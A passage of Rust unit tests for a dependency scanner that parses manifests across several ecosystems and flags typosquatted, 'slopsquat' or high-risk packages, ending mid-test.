    fn package_lock_alias_hardening_preserves_optional_and_workspace_entries() {
        let lock = r#"{
          "lockfileVersion": 3,
          "packages": {
            "": {
              "optionalDependencies": {
                "platform-only": "npm:lodash@4.17.21"
              }
            },
            "packages/workspace": {
              "name": "@scope/workspace",
              "version": "1.2.3"
            }
          }
        }"#;
        let deps = parse_package_lock(lock)
            .expect("an absent optional alias and a regular workspace entry remain valid");
        assert_eq!(deps.len(), 1);
        assert_eq!(deps[0].name, "@scope/workspace");
        assert_eq!(deps[0].alias, None);
        assert_eq!(deps[0].version, VersionIntent::Resolved("1.2.3".into()));
    }

    #[test]
    fn package_lock_name_from_path_handles_all_forms() {
        assert_eq!(
            package_lock_name_from_path("node_modules/lodash").as_deref(),
            Some("lodash")
        );
        assert_eq!(
            package_lock_name_from_path("node_modules/a/node_modules/@s/b").as_deref(),
            Some("@s/b")
        );
        assert_eq!(package_lock_name_from_path(""), None);
    }

    #[test]
    fn parse_requirements_txt_extracts_bare_names() {
        let text = "\
# a comment
requests>=2.28.0
flask[async]==3.0.0
django ; python_version < \"3.9\"

-r other-requirements.txt
--index-url https://pypi.org/simple
numpy  # inline comment
git+https://github.com/x/y.git
";
        let deps = parse_requirements_txt(text);
        let names: Vec<&str> = deps.iter().map(|d| d.name.as_str()).collect();
        assert!(names.contains(&"requests"));
        assert!(names.contains(&"flask"), "extras must be stripped");
        assert!(names.contains(&"django"), "env markers must be stripped");
        // The `<` inside the marker must NOT be read as django's version spec.
        let django = deps
            .iter()
            .find(|d| d.name == "django")
            .expect("django dep");
        assert_eq!(
            django.version,
            crate::version_intent::VersionIntent::Unspecified,
            "a marker comparator must not be read as a version constraint"
        );
        assert!(names.contains(&"numpy"), "inline comment must be stripped");
        // pip directives and VCS installs must NOT yield a name.
        assert!(!names.iter().any(|n| n.contains("other-requirements")));
        assert!(!names.iter().any(|n| n.contains("github")));
    }

    #[test]
    fn python_requirement_name_strips_specifiers() {
        assert_eq!(
            python_requirement_name("requests>=2.0").as_deref(),
            Some("requests")
        );
        assert_eq!(
            python_requirement_name("flask[async]").as_deref(),
            Some("flask")
        );
        assert_eq!(
            python_requirement_name("pkg @ file:///x").as_deref(),
            Some("pkg")
        );
        assert_eq!(python_requirement_name(""), None);
    }

    #[test]
    fn python_requirement_spec_strips_inline_comment() {
        // An inline `#` comment must not leak into the version token: otherwise an EXACT pin
        // (`malware==1.0.0 # note`) degrades to a Constraint/Unresolved and a confirmed
        // Critical hit is silently downgraded to a Warn.
        assert_eq!(
            python_requirement_spec("malware==1.0.0 # pinned safe version"),
            "==1.0.0"
        );
        assert_eq!(
            python_requirement_spec("pkg==2.3.4\t# tab comment"),
            "==2.3.4"
        );
        // No inline comment: unchanged (a `#` without leading whitespace is not a comment).
        assert_eq!(python_requirement_spec("pkg>=1.0,<2.0"), ">=1.0,<2.0");
    }

    #[test]
    fn requirements_txt_pinned_dep_carries_version_intent() {
        let deps = parse_requirements_txt(
            "requests==2.28.1\nflask>=2.0,<3.0\nbare-pkg\nevil==1.0; python_version<\"3.9\"\n",
        );
        let requests = deps.iter().find(|d| d.name == "requests").unwrap();
        assert_eq!(requests.version, VersionIntent::Exact("2.28.1".to_string()));
        // A marker-qualified pin only applies conditionally -> unresolved, not Exact.
        let evil = deps.iter().find(|d| d.name == "evil").unwrap();
        assert!(
            matches!(evil.version, VersionIntent::Constraint { parsed: None, .. }),
            "marker-qualified pin must be an unresolved Constraint: {:?}",
            evil.version
        );
        let flask = deps.iter().find(|d| d.name == "flask").unwrap();
        assert!(matches!(
            flask.version,
            VersionIntent::Constraint {
                parsed: Some(_),
                ..
            }
        ));
        let bare = deps.iter().find(|d| d.name == "bare-pkg").unwrap();
        assert_eq!(bare.version, VersionIntent::Unspecified);
    }

    #[test]
    fn pyproject_pep621_pinned_dep_is_exact() {
        let toml = "[project]\ndependencies = [\"requests==2.28.1\", \"flask\"]\n";
        let deps = parse_pyproject_toml(toml).unwrap();
        let requests = deps.iter().find(|d| d.name == "requests").unwrap();
        assert_eq!(requests.version, VersionIntent::Exact("2.28.1".to_string()));
        let flask = deps.iter().find(|d| d.name == "flask").unwrap();
        assert_eq!(flask.version, VersionIntent::Unspecified);
    }

    #[test]
    fn npm_partial_version_is_range_not_exact() {
        // node-semver: `1.2` == `1.2.x` (a range); full `1.2.3` is exact.
        assert!(matches!(
            npm_manifest_intent("1.2"),
            VersionIntent::Constraint {
                parsed: Some(_),
                ..
            }
        ));
        assert_eq!(
            npm_manifest_intent("1.2.3"),
            VersionIntent::Exact("1.2.3".to_string())
        );
        // A pathological u64::MAX segment must not overflow or become a bogus
        // exact version; it remains an unresolved npm X-range.
        assert!(matches!(
            npm_manifest_intent("18446744073709551615"),
            VersionIntent::Constraint { parsed: None, .. }
        ));
    }

    #[test]
    fn parse_pyproject_pep621_dependencies() {
        let text = r#"
[project]
name = "app"
dependencies = ["requests>=2.0", "click"]

[project.optional-dependencies]
dev = ["pytest>=7.0", "black"]
"#;
        let deps = parse_pyproject_toml(text).expect("valid TOML parses");
        let names: Vec<&str> = deps.iter().map(|d| d.name.as_str()).collect();
        assert!(names.contains(&"requests"));
        assert!(names.contains(&"click"));
        let pytest = deps.iter().find(|d| d.name == "pytest").unwrap();
        assert!(pytest.dev, "optional-dependencies are dev-tagged");
    }

    #[test]
    fn parse_pyproject_poetry_dependencies() {
        let text = r#"
[tool.poetry.dependencies]
python = "^3.10"
requests = "^2.28"

[tool.poetry.group.dev.dependencies]
pytest = "^7.0"
"#;
        let deps = parse_pyproject_toml(text).expect("valid TOML parses");
        let names: Vec<&str> = deps.iter().map(|d| d.name.as_str()).collect();
        assert!(names.contains(&"requests"));
        assert!(
            !names.contains(&"python"),
            "the python interpreter constraint is not a dependency"
        );
        let pytest = deps.iter().find(|d| d.name == "pytest").unwrap();
        assert!(pytest.dev, "poetry dev group must be dev-tagged");
    }

    #[test]
    fn parse_pyproject_handles_malformed() {
        // Malformed TOML → `None` (the manifest could not be parsed).
        assert!(parse_pyproject_toml("[[[not toml").is_none());
    }

    #[test]
    fn parse_cargo_toml_extracts_all_dep_tables() {
        let text = r#"
[package]
name = "app"

[dependencies]
serde = "1.0"
tokio = { version = "1", features = ["full"] }

[dev-dependencies]
criterion = "0.5"

[build-dependencies]
cc = "1.0"
"#;
        let deps = parse_cargo_toml(text).expect("valid TOML parses");
        let names: Vec<&str> = deps.iter().map(|d| d.name.as_str()).collect();
        assert!(names.contains(&"serde"));
        assert!(names.contains(&"tokio"));
        assert!(names.contains(&"cc"));
        let criterion = deps.iter().find(|d| d.name == "criterion").unwrap();
        assert!(criterion.dev);
    }

    #[test]
    fn parse_cargo_toml_version_is_a_caret_constraint_not_exact() {
        // A Cargo.toml requirement is a SemVer range: a plain `serde = "1.0.193"` is a
        // caret requirement (^1.0.193), NOT an exact pin (only `=1.0.193` is). The manifest
        // scanner must use from_cargo_version like the CLI cargo path, or it silently
        // misses a threat whose resolved version differs from the literal token.
        let text = r#"
[package]
name = "app"

[dependencies]
serde = "1.0.193"
pinned = "=2.3.4"
"#;
        let deps = parse_cargo_toml(text).expect("valid TOML parses");
        let serde = deps.iter().find(|d| d.name == "serde").unwrap();
        assert!(
            matches!(&serde.version, VersionIntent::Constraint { raw, .. } if raw == "1.0.193"),
            "a plain Cargo.toml version is a caret constraint, got {:?}",
            serde.version
        );
        let pinned = deps.iter().find(|d| d.name == "pinned").unwrap();
        assert_eq!(pinned.version, VersionIntent::Exact("2.3.4".to_string()));
    }

    #[test]
    fn parse_cargo_toml_resolves_package_rename() {
        // `[dependencies] foo = { package = "real-crate" }` — the real crate
        // name must be scored, not the table key.
        let text = r#"
[dependencies]
foo = { version = "1", package = "real-crate" }
"#;
        let deps = parse_cargo_toml(text).expect("valid TOML parses");
        assert!(
            deps.iter().any(|d| d.name == "real-crate"),
            "the renamed-to crate must be scored: {deps:?}"
        );
        assert!(!deps.iter().any(|d| d.name == "foo"));
    }

    #[test]
    fn parse_cargo_toml_reads_target_specific_deps() {
        let text = r#"
[target.'cfg(unix)'.dependencies]
libc = "0.2"
"#;
        let deps = parse_cargo_toml(text).expect("valid TOML parses");
        assert!(deps.iter().any(|d| d.name == "libc"));
    }

    #[test]
    fn parse_go_mod_reads_block_and_single_require() {
        let text = "\
module example.com/app

go 1.21

require github.com/pkg/errors v0.9.1

require (
    github.com/spf13/cobra v1.7.0
    golang.org/x/sync v0.3.0 // indirect
)
";
        let deps = parse_go_mod(text);
        let names: Vec<&str> = deps.iter().map(|d| d.name.as_str()).collect();
        assert!(names.contains(&"github.com/pkg/errors"));
        assert!(names.contains(&"github.com/spf13/cobra"));
        assert!(
            names.contains(&"golang.org/x/sync"),
            "the // indirect comment must be stripped, name kept"
        );
    }

    #[test]
    fn parse_gemfile_reads_gem_directives_and_groups() {
        let text = "\
source 'https://rubygems.org'

gem 'rails', '~> 7.0'
gem \"puma\"

group :development, :test do
  gem 'rspec'
end
";
        let deps = parse_gemfile(text);
        let names: Vec<&str> = deps.iter().map(|d| d.name.as_str()).collect();
        assert!(names.contains(&"rails"));
        assert!(names.contains(&"puma"));
        let rspec = deps.iter().find(|d| d.name == "rspec").unwrap();
        assert!(rspec.dev, "a gem in a :test group must be dev-tagged");
    }

    #[test]
    fn parse_gemfile_carries_version_intent() {
        // The Gemfile parser must carry version intent (like requirements.txt / Cargo.toml)
        // so a safe PINNED version does not raise a version-agnostic false-positive warning.
        let text = "\
gem 'pinned', '= 1.2.3'
gem 'bare', '4.5.6'
gem 'ranged', '~> 2.0'
gem 'optioned', require: false
gem 'plain'
";
        let deps = parse_gemfile(text);
        let v = |n: &str| deps.iter().find(|d| d.name == n).map(|d| d.version.clone());
        // `= 1.2.3` and a bare `4.5.6` are exact gem pins.
        assert_eq!(v("pinned"), Some(VersionIntent::Exact("1.2.3".to_string())));
        assert_eq!(v("bare"), Some(VersionIntent::Exact("4.5.6".to_string())));
        // `~> 2.0` is a range constraint.
        assert!(matches!(
            v("ranged"),
            Some(VersionIntent::Constraint { .. })
        ));
        // An option value (not a version) and a bare name are Unspecified.
        assert_eq!(v("optioned"), Some(VersionIntent::Unspecified));
        assert_eq!(v("plain"), Some(VersionIntent::Unspecified));
    }

    #[test]
    fn parse_gemfile_nested_non_dev_group_keeps_dev_tag() {
        // A non-dev group nested inside a `:development` group: its closing
        // `end` must not clear the dev tag of gems that follow it but are
        // still inside the outer dev group.
        let text = "\
group :development do
  gem 'beforegem'
  group :assets do
    gem 'innergem'
  end
  gem 'aftergem'
end
gem 'toplevelgem'
";
        let deps = parse_gemfile(text);
        let dev = |n: &str| deps.iter().find(|d| d.name == n).unwrap().dev;
        assert!(dev("beforegem"), "a gem before the nested group is dev");
        assert!(
            dev("aftergem"),
            "a gem after a nested non-dev group, still inside :development, must stay dev-tagged"
        );
        assert!(!dev("toplevelgem"), "a top-level gem is not dev");
    }

    #[test]
    fn plausible_package_name_rejects_garbage() {
        assert!(is_plausible_package_name("react"));
        assert!(is_plausible_package_name("@scope/pkg"));
        assert!(is_plausible_package_name("github.com/x/y"));
        assert!(!is_plausible_package_name(""));
        assert!(!is_plausible_package_name("has spaces"));
        assert!(!is_plausible_package_name("{table}"));
    }

    #[test]
    fn hallucinated_shape_flags_lang_prefix_descriptive_name() {
        let shape = hallucinated_name_shape("python-requests-helper");
        assert!(shape.is_some(), "lang prefix + descriptive name is a shape");
        assert!(shape.unwrap().contains("python"));
    }

    #[test]
    fn hallucinated_shape_flags_filler_word_stack() {
        let shape = hallucinated_name_shape("data-utils-helper");
        assert!(
            shape.is_some(),
            "a name that is mostly filler words is a shape"
        );
    }

    #[test]
    fn hallucinated_shape_ignores_normal_names() {
        // Real, normal package names must NOT match a hallucinated shape.
        assert!(hallucinated_name_shape("lodash").is_none());
        assert!(hallucinated_name_shape("react").is_none());
        assert!(hallucinated_name_shape("left-pad").is_none());
        assert!(hallucinated_name_shape("body-parser").is_none());
    }

    #[test]
    fn hallucinated_shape_flags_long_descriptive_name() {
        // 4+ tokens with a filler word.
        let shape = hallucinated_name_shape("acme-data-sync-helper-module");
        assert!(shape.is_some());
    }

    #[test]
    fn slopsquat_clear_for_known_popular() {
        let a = slopsquat("react", &NameVsPopular::KnownPopular, None, Ecosystem::Npm);
        assert_eq!(
            a,
            SlopsquatAssessment::Clear,
            "a known-popular package is never slopsquat"
        );
    }

    #[test]
    fn slopsquat_clear_for_normal_unknown_name() {
        // Unknown, but a normal single-token name and no popular anchor.
        let a = slopsquat(
            "mycompanyinternal",
            &NameVsPopular::Unknown,
            None,
            Ecosystem::Npm,
        );
        assert!(
            !a.is_suspicious(),
            "an unknown name with no hallucinated shape and no anchor is not slopsquat"
        );
    }

    #[test]
    fn slopsquat_fires_on_hallucinated_shape_near_popular() {
        // Hallucinated shape (lang prefix + descriptive) AND near a popular
        // package (edit-distance near-miss supplied as the classification).
        let near = NameVsPopular::NearPopular {
            popular_name: "requests".to_string(),
            distance: 1,
        };
        let a = slopsquat("python-requests-helper", &near, None, Ecosystem::PyPI);
        match a {
            SlopsquatAssessment::Suspicious {
                reasons,
                near_popular,
            } => {
                assert_eq!(near_popular, "requests");
                assert!(!reasons.is_empty());
            }
            SlopsquatAssessment::Clear => {
                panic!("hallucinated shape + near-popular anchor must fire")
            }
        }
    }

    #[test]
    fn slopsquat_does_not_fire_on_shape_alone() {
        // A hallucinated shape but NO popular anchor (Unknown, no DB) must not
        // fire — the anchor is required to keep false positives down.
        let a = slopsquat(
            "data-utils-helper",
            &NameVsPopular::Unknown,
            None,
            Ecosystem::Npm,
        );
        assert!(
            !a.is_suspicious(),
            "a hallucinated shape with no popular anchor must not fire"
        );
    }

    #[test]
    fn slopsquat_does_not_fire_on_anchor_alone() {
        // A near-popular miss but a NORMAL (non-hallucinated) name must not
        // fire as slopsquat — that is the plain `similar_name` case.
        let near = NameVsPopular::NearPopular {
            popular_name: "lodash".to_string(),
            distance: 1,
        };
        let a = slopsquat("lodahs", &near, None, Ecosystem::Npm);
        assert!(
            !a.is_suspicious(),
            "a near-miss with a normal name shape is similar_name, not slopsquat"
        );
    }

    fn assessment_with(
        name: &str,
        name_vs_popular: NameVsPopular,
        malicious_typosquat_of: Option<String>,
        slop: SlopsquatAssessment,
        allowlisted: bool,
    ) -> DependencyAssessment {
        let signals = PackageSignals {
            ecosystem: Ecosystem::Npm,
            name: name.to_string(),
            version: None,
            threat_db_missing: false,
            name_vs_popular,
            malicious_typosquat_of,
            content_signals: ContentSignals::NotInspected,
            api: ApiSignals::offline(),
        };
        DependencyAssessment {
            dependency: DeclaredDependency {
                name: name.to_string(),
                alias: None,
                ecosystem: Ecosystem::Npm,
                version: VersionIntent::Unspecified,
                dev: false,
            },
            manifest: "package.json".to_string(),
            risk: package_risk::score_package(&signals),
            slopsquat: slop,
            threat_assessment: None,
            allowlisted,
        }
    }

    #[test]
    fn findings_for_allowlisted_dependency_are_suppressed() {
        let a = assessment_with(
            "evil-pkg",
            NameVsPopular::NearPopular {
                popular_name: "react".to_string(),
                distance: 1,
            },
            Some("react".to_string()),
            SlopsquatAssessment::clear(),
            /* allowlisted = */ true,
        );
        let policy = crate::policy::Policy::default();
        assert!(
            findings_for(&a, &policy).is_empty(),
            "an allowlisted dependency must yield no findings"
        );
    }

    #[test]
    fn findings_for_confirmed_typosquat_is_high() {
        let a = assessment_with(
            "raect",
            NameVsPopular::NearPopular {
                popular_name: "react".to_string(),
                distance: 1,
            },
            Some("react".to_string()),
            SlopsquatAssessment::clear(),
            false,
        );
        let policy = crate::policy::Policy::default();
        let findings = findings_for(&a, &policy);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, RuleId::ThreatPackageTyposquat);
        assert_eq!(findings[0].severity, Severity::High);
    }

    #[test]
    fn findings_for_slopsquat_is_medium_suspicious_package() {
        let slop = SlopsquatAssessment::Suspicious {
            reasons: vec!["test reason".to_string()],
            near_popular: "requests".to_string(),
        };
        let a = assessment_with(
            "python-requests-helper",
            NameVsPopular::Unknown,
            None,
            slop,
            false,
        );
        let policy = crate::policy::Policy::default();
        let findings = findings_for(&a, &policy);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, RuleId::ThreatSuspiciousPackage);
        assert_eq!(findings[0].severity, Severity::Medium);
        assert!(findings[0].title.contains("slopsquat"));
    }

    #[test]
    fn findings_for_similar_name_only_is_medium() {
        let a = assessment_with(
            "lodahs",
            NameVsPopular::NearPopular {
                popular_name: "lodash".to_string(),
                distance: 1,
            },
            None,
            SlopsquatAssessment::clear(),
            false,
        );
        let policy = crate::policy::Policy::default();
        let findings = findings_for(&a, &policy);
        assert_eq!(findings.len(), 1);
        assert_eq!(findings[0].rule_id, RuleId::ThreatPackageSimilarName);
    }

    #[test]
    fn findings_for_clean_dependency_are_empty() {
        let a = assessment_with(
            "react",
            NameVsPopular::KnownPopular,
            None,
            SlopsquatAssessment::clear(),
            false,
        );
        let policy = crate::policy::Policy::default();
        assert!(findings_for(&a, &policy).is_empty());
    }

    #[test]
    fn findings_for_provenance_only_high_risk_emits_finding() {
        // PR #121 fix-list item 2 regression pin — a dependency with no
        // name-shape risk but a High/Critical provenance score MUST emit a
        // finding (previously it produced none). The fully-loaded provenance
        // stacks enough points to cross the High threshold.
        #[allow(deprecated)]
        let provenance = package_risk::ApiProvenance {
            source: "npm".to_string(),
            package_age_days: Some(1),
            latest_version_age_days: Some(0),
            ownership_transferred: Some(true),
            version_spike: Some(true),
            recent_downloads: Some(3),
            has_source_repo: Some(false),
            yanked_or_deprecated: true,
            latest_version: Some("9.9.9".to_string()),
            ..Default::default()
        };
        let signals = PackageSignals {
            ecosystem: Ecosystem::Npm,
            name: "totally-unknown-pkg".to_string(),
            version: None,
            threat_db_missing: false,
            name_vs_popular: NameVsPopular::Unknown,
            malicious_typosquat_of: None,
            content_signals: ContentSignals::NotInspected,
            api: ApiSignals::Available { provenance },
        };
        let breakdown = package_risk::score_package(&signals);
        assert!(
            matches!(breakdown.risk_level, "high" | "critical"),
            "test fixture must produce a High/Critical score for the \
             provenance-only path to exercise: score={} level={}",
            breakdown.score,
            breakdown.risk_level,
        );
        let assessment = DependencyAssessment {
            dependency: DeclaredDependency {
                name: "totally-unknown-pkg".to_string(),
                alias: None,
                ecosystem: Ecosystem::Npm,
                version: VersionIntent::Unspecified,
                dev: false,
            },
            manifest: "package.json".to_string(),
            risk: breakdown,
            slopsquat: SlopsquatAssessment::clear(),
            threat_assessment: None,
            allowlisted: false,
        };
        let policy = crate::policy::Policy::default();
        let findings = findings_for(&assessment, &policy);
        assert!(
            !findings.is_empty(),
            "provenance-only High/Critical risk MUST emit a finding"
        );
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::ThreatSuspiciousPackage),
            "expected a ThreatSuspiciousPackage finding, got {:?}",
            findings.iter().map(|f| f.rule_id).collect::<Vec<_>>(),
        );
        // M6 ch7: severity is High when score >= block_aggregate_score (76)
        // and Medium when warn_aggregate_score <= score < block_aggregate_score
        // (51..76). Both fire — the test only pins that *something* fires.
        assert!(
            findings.iter().any(|f| matches!(
                f.severity,
                Severity::Medium | Severity::High | Severity::Critical
            )),
            "provenance-only finding must be Medium+, got {:?}",
            findings.iter().map(|f| f.severity).collect::<Vec<_>>(),
        );
    }

    #[test]
    fn findings_for_low_or_medium_risk_with_no_name_shape_emits_nothing() {
        // The provenance-only fall-through fires ONLY on High/Critical; a
        // Low/Medium score with no name-shape signal stays clean (keeps the
        // threshold conservative).
        let signals = PackageSignals {
            ecosystem: Ecosystem::Npm,
            name: "ordinary-pkg".to_string(),
            version: None,
            threat_db_missing: false,
            name_vs_popular: NameVsPopular::Unknown,
            malicious_typosquat_of: None,
            content_signals: ContentSignals::NotInspected,
            api: ApiSignals::offline(), // offline → no api factors
        };
        let breakdown = package_risk::score_package(&signals);
        assert!(
            matches!(breakdown.risk_level, "low" | "medium"),
            "offline + unknown name must score Low/Medium: score={} level={}",
            breakdown.score,
            breakdown.risk_level,
        );
        let assessment = DependencyAssessment {
            dependency: DeclaredDependency {
                name: "ordinary-pkg".to_string(),
                alias: None,
                ecosystem: Ecosystem::Npm,
                version: VersionIntent::Unspecified,
                dev: false,
            },
            manifest: "package.json".to_string(),
            risk: breakdown,
            slopsquat: SlopsquatAssessment::clear(),
            threat_assessment: None,
            allowlisted: false,
        };
        let policy = crate::policy::Policy::default();
        assert!(
            findings_for(&assessment, &policy).is_empty(),
            "Low/Medium provenance-only score with no name-shape signal must \
             not emit a finding"
        );
    }

    #[test]
    fn typosquat_policy_fires_when_api_signals_unavailable() {
        // Regression: the offline PackagePolicyTyposquatDistance gate used to be
        // skipped when api_signals was not Available, losing typosquat findings
        // on a degraded `--online` scan. Pin that it fires regardless of API state.
        let signals = PackageSignals {
            ecosystem: Ecosystem::Npm,
            name: "reaqt".to_string(),
            version: None,
            threat_db_missing: false,
            name_vs_popular: NameVsPopular::NearPopular {
                popular_name: "react".to_string(),
                distance: 1,
            },
            malicious_typosquat_of: None,
            content_signals: ContentSignals::NotInspected,
            // Critically, the registry call FAILED — we have no provenance.
            api: ApiSignals::unavailable("simulated network timeout"),
        };
        let breakdown = package_risk::score_package(&signals);
        let assessment = DependencyAssessment {
            dependency: DeclaredDependency {
                name: "reaqt".to_string(),
                alias: None,
                ecosystem: Ecosystem::Npm,
                version: VersionIntent::Unspecified,
                dev: false,
            },
            manifest: "package.json".to_string(),
            risk: breakdown,
            slopsquat: SlopsquatAssessment::clear(),
            threat_assessment: None,
            allowlisted: false,
        };
        // Configure a typosquat-distance policy threshold.
        let mut policy = crate::policy::Policy::default();
        policy.package_policy.block_typosquat_distance = Some(2);

        let findings = policy_findings_for_assessment(&assessment, &policy);
        assert!(
            findings
                .iter()
                .any(|f| f.rule_id == RuleId::PackagePolicyTyposquatDistance),
            "PackagePolicyTyposquatDistance must fire even when API is \
             unavailable — got rule_ids: {:?}",
            findings.iter().map(|f| f.rule_id).collect::<Vec<_>>(),
        );
    }

    #[test]
    fn scan_discovers_and_scores_a_temp_project() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"dependencies":{"react":"^18.0.0"}}"#,
        )
        .unwrap();
        std::fs::write(
            dir.path().join("Cargo.toml"),
            "[dependencies]\nserde = \"1.0\"\n",
        )
        .unwrap();

        let never_allowlisted = |_eco: Ecosystem, _name: &str| false;
        let request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allowlisted,
            mode: ScanMode::Manifests,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.manifests.len(), 2, "both manifests discovered");
        assert_eq!(report.dependency_count, 2);
        assert!(!report.online);
        // With no threat DB, names classify as Unknown — no findings, but a
        // note about the missing DB is present.
        assert!(report
            .notes
            .iter()
            .any(|n| n.note.contains("threat database")));
    }

    #[test]
    fn scan_skips_node_modules_and_target() {
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("package.json"), r#"{"dependencies":{}}"#).unwrap();
        // A manifest *inside* node_modules must NOT be discovered.
        let nm = dir.path().join("node_modules").join("dep");
        std::fs::create_dir_all(&nm).unwrap();
        std::fs::write(nm.join("package.json"), r#"{"dependencies":{}}"#).unwrap();

        let manifests = discover_manifests(dir.path());
        assert_eq!(
            manifests.len(),
            1,
            "node_modules must be skipped: {manifests:?}"
        );
    }

    #[test]
    fn scan_of_single_manifest_file_works() {
        let dir = tempfile::tempdir().unwrap();
        let manifest = dir.path().join("Cargo.toml");
        std::fs::write(&manifest, "[dependencies]\nserde = \"1\"\n").unwrap();

        let manifests = discover_manifests(&manifest);
        assert_eq!(manifests.len(), 1);
        assert_eq!(manifests[0].kind, ManifestKind::CargoToml);
    }

    #[test]
    fn scan_handles_empty_directory() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        let never_allowlisted = |_eco: Ecosystem, _name: &str| false;
        let request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &never_allowlisted,
            mode: ScanMode::Manifests,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.dependency_count, 0);
        assert_eq!(report.verdict.action, Action::Allow);
        assert!(report
            .notes
            .iter()
            .any(|n| n.note.contains("no dependency manifests")));
    }

    #[test]
    fn scan_allowlist_suppresses_findings() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        // A near-popular dependency would normally yield a finding; an
        // allowlist predicate matching it suppresses the finding but the
        // assessment is still reported.
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("package.json"),
            r#"{"dependencies":{"my-internal-pkg":"1.0.0"}}"#,
        )
        .unwrap();
        let allow_all = |_eco: Ecosystem, _name: &str| true;
        let request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Off,
            is_allowlisted: &allow_all,
            mode: ScanMode::Manifests,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: None,
        };
        let report = scan(&request);
        assert_eq!(report.allowlisted_count(), 1);
        assert!(report.verdict.findings.is_empty());
    }

    #[test]
    fn unavailable_policy_refuses_before_registry_resolution() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        let manifest = dir.path().join("package.json");
        std::fs::write(&manifest, r#"{"dependencies":{"legacy-tool":"1.0.0"}}"#).unwrap();
        let calls = std::cell::Cell::new(0);
        let resolver = |_: Ecosystem, _: &str, _: Option<&str>| {
            calls.set(calls.get() + 1);
            ApiSignals::offline()
        };
        let unavailable = crate::policy::Policy::fail_closed_policy();
        let closed = crate::policy::Policy::try_parse_yaml("fail_mode: closed\n").unwrap();
        let mut request = ScanRequest {
            root: dir.path(),
            db: None,
            online: OnlineMode::Resolver(&resolver),
            is_allowlisted: &never_allow,
            mode: ScanMode::Manifests,
            installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
            policy: Some(&unavailable),
        };
        for mode in [
            ScanMode::Installed,
            ScanMode::SpecificLockfile(manifest),
            ScanMode::Manifests,
        ] {
            request.mode = mode;
            let report = scan(&request);
            assert_eq!(report.action(), Action::Block);
            assert_eq!(
                report.verdict.findings[0].rule_id,
                RuleId::AnalysisIncomplete
            );
            assert!(report.assessments.is_empty());
            assert!(report.integrity.is_none());
            assert!(!report.online);
        }
        assert_eq!(calls.get(), 0);

        request.policy = Some(&closed);
        let report = scan(&request);
        assert_eq!(report.action(), Action::Allow);
        assert_eq!(report.assessments[0].dependency.name, "legacy-tool");
        assert_eq!(calls.get(), 1);
    }

    #[test]
    fn explicit_age_policy_honors_scan_completeness_and_package_exemptions_offline() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(dir.path().join("requirements.txt"), "probe==1.2.3\n").unwrap();
        let scan_with = |policy: &crate::policy::Policy| {
            scan(&ScanRequest {
                root: dir.path(),
                db: None,
                online: OnlineMode::Off,
                is_allowlisted: &never_allow,
                mode: ScanMode::Manifests,
                installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
                policy: Some(policy),
            })
        };
        let mut policy = crate::policy::Policy::default();
        policy.package_policy.warn_newer_than_days = Some(0);
        assert_eq!(scan_with(&policy).action(), Action::Warn);
        policy.scan.require_complete = true;
        policy
            .severity_overrides
            .insert("analysis_incomplete".into(), Severity::Info);
        assert_eq!(scan_with(&policy).action(), Action::Block);
        policy.allowlist_rules.push(crate::policy::AllowlistRule {
            rule_id: RuleId::PackagePolicyNewerThanDays.to_string(),
            patterns: vec!["probe".into()],
        });
        assert_eq!(scan_with(&policy).action(), Action::Allow);
    }

    #[test]
    fn go_rule_exemptions_preserve_module_case_for_findings_and_age_gaps() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
            dir.path().join("go.mod"),
            "require example.test/M v1.0.0\nrequire example.test/m v1.0.0\n",
        )
        .unwrap();
        let young = |_: Ecosystem, _: &str, _: Option<&str>| ApiSignals::Available {
            provenance: package_risk::ApiProvenance {
                package_age_days: Some(1),
                ..Default::default()
            },
        };
        for (pattern, online, expected) in [
            (
                "example.test/M",
                OnlineMode::Resolver(&young),
                RuleId::PackagePolicyNewerThanDays,
            ),
            (
                "GO:example.test/M",
                OnlineMode::Off,
                RuleId::AnalysisIncomplete,
            ),
        ] {
            let mut policy = crate::policy::Policy::default();
            policy.package_policy.block_newer_than_days = Some(7);
            policy.scan.require_complete = true;
            policy.allowlist_rules.push(crate::policy::AllowlistRule {
                rule_id: "PACKAGE_POLICY_NEWER_THAN_DAYS".into(),
                patterns: vec![pattern.into()],
            });
            let report = scan(&ScanRequest {
                root: dir.path(),
                db: None,
                online,
                is_allowlisted: &|eco, name| package_allowlisted(&policy, eco, name),
                mode: ScanMode::Manifests,
                installed_max_entries: DEFAULT_MAX_INSTALLED_ENTRIES,
                policy: Some(&policy),
            });
            assert_eq!(report.action(), Action::Block);
            assert_eq!(report.allowlisted_count(), 0);
            let mut evidence = report
                .verdict
                .findings
                .iter()
                .filter(|f| f.rule_id == expected)
                .flat_map(|f| &f.evidence);
            assert!(matches!(
                evidence.next(),
                Some(Evidence::Text { detail }) if detail.contains("package=example.test/m ")
            ));
            assert!(evidence.next().is_none());
        }
    }

    #[test]
    fn a_vulnerability_lookup_without_an_answer_is_reported() {
        let _shared_state = tirith_test_support::SharedStateGuard::acquire();
        let dir = tempfile::tempdir().unwrap();
        std::fs::write(
